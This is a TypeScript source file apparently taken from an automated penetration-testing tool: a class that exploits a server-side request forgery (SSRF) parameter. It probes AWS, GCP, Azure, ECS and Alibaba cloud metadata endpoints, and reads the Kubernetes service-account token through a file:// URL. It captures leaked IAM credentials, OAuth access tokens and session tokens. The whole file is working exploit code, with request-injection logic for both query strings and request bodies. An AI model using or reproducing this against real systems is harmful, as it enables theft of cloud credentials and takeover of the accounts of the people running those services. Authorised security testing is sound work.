import type { RequestCoordinator } from '../shared/request-coordinator';
import type { HttpRequest, HttpResponse } from '../shared/types/common';

export interface CloudMetadataResult {
  provider: 'aws' | 'gcp' | 'azure' | 'alibaba' | 'ecs' | 'k8s' | 'unknown';
  accessible: boolean;
  leaked_data: string | null;
  evidence: HttpResponse | null;
}

export class CloudMetadataProber {
  constructor(
    private coordinator: RequestCoordinator,
    private agent_id: string,
  ) {}

  async probe_all(ssrf_base: HttpRequest, url_param: string): Promise<CloudMetadataResult[]> {
    const results: CloudMetadataResult[] = [];

    // AWS IMDSv1
    const aws_urls = [
      'http://169.254.169.254/latest/meta-data/',
      'http://169.254.169.254/latest/meta-data/iam/security-credentials/',
      'http://169.254.169.254/latest/user-data',
    ];
    for (const u of aws_urls) {
      const resp = await this.probe_url(ssrf_base, url_param, u);
      if (resp && /ami-id|instance-id|instance-type|role/i.test(resp.body)) {
        results.push({
          provider: 'aws',
          accessible: true,
          leaked_data: resp.body.slice(0, 500),
          evidence: resp,
        });
        break;
      }
    }

    // AWS IMDSv2 (토큰 먼저)
    try {
      const token_resp = await this.probe_url(
        { ...ssrf_base, method: 'PUT', headers: { ...ssrf_base.headers, 'X-aws-ec2-metadata-token-ttl-seconds': '21600' } },
        url_param,
        'http://169.254.169.254/latest/api/token',
      );
      if (token_resp && token_resp.status === 200 && token_resp.body.length > 10) {
        // 토큰 획득 성공 → IMDSv2 동작
        results.push({
          provider: 'aws',
          accessible: true,
          leaked_data: 'IMDSv2 token 획득 성공 — 후속 요청으로 credentials 가능',
          evidence: token_resp,
        });
      }
    } catch {
      // ignore
    }

    // GCP
    const gcp_resp = await this.probe_url(
      {
        ...ssrf_base,
        headers: { ...ssrf_base.headers, 'Metadata-Flavor': 'Google' },
      },
      url_param,
      'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token',
    );
    if (gcp_resp && /access_token|project-id/.test(gcp_resp.body)) {
      results.push({
        provider: 'gcp',
        accessible: true,
        leaked_data: gcp_resp.body.slice(0, 500),
        evidence: gcp_resp,
      });
    }

    // Azure
    const azure_resp = await this.probe_url(
      { ...ssrf_base, headers: { ...ssrf_base.headers, Metadata: 'true' } },
      url_param,
      'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/',
    );
    if (azure_resp && /access_token|client_id/.test(azure_resp.body)) {
      results.push({
        provider: 'azure',
        accessible: true,
        leaked_data: azure_resp.body.slice(0, 500),
        evidence: azure_resp,
      });
    }

    // ECS
    const ecs_resp = await this.probe_url(
      ssrf_base,
      url_param,
      'http://169.254.170.2/v2/credentials/',
    );
    if (ecs_resp && /AccessKeyId|SessionToken/.test(ecs_resp.body)) {
      results.push({
        provider: 'ecs',
        accessible: true,
        leaked_data: ecs_resp.body.slice(0, 500),
        evidence: ecs_resp,
      });
    }

    // Alibaba Cloud (ECS) 메타데이터 — 100.100.100.200
    const ali_resp = await this.probe_url(
      ssrf_base,
      url_param,
      'http://100.100.100.200/latest/meta-data/ram/security-credentials/',
    );
    if (ali_resp && /AccessKeyId|SecurityToken|instance-id|region-id/i.test(ali_resp.body)) {
      results.push({
        provider: 'alibaba',
        accessible: true,
        leaked_data: ali_resp.body.slice(0, 500),
        evidence: ali_resp,
      });
    }

    // Kubernetes ServiceAccount
    const k8s_resp = await this.probe_url(
      ssrf_base,
      url_param,
      'file:///var/run/secrets/kubernetes.io/serviceaccount/token',
    );
    if (k8s_resp && k8s_resp.body.includes('eyJ')) {
      results.push({
        provider: 'k8s',
        accessible: true,
        leaked_data: k8s_resp.body.slice(0, 500),
        evidence: k8s_resp,
      });
    }

    return results;
  }

  private async probe_url(
    base: HttpRequest,
    param: string,
    value: string,
  ): Promise<HttpResponse | null> {
    try {
      const url = new URL(base.url);
      if (url.searchParams.has(param) || base.method === 'GET') {
        url.searchParams.set(param, value);
        return await this.coordinator.execute(this.agent_id, { ...base, url: url.toString() });
      }
    } catch {
      // fallthrough
    }
    try {
      let body = base.body ?? '';
      if (body.trim().startsWith('{')) {
        const obj = JSON.parse(body) as Record<string, unknown>;
        obj[param] = value;
        body = JSON.stringify(obj);
      } else {
        const p = new URLSearchParams(body);
        p.set(param, value);
        body = p.toString();
      }
      return await this.coordinator.execute(this.agent_id, { ...base, body });
    } catch {
      return null;
    }
  }
}
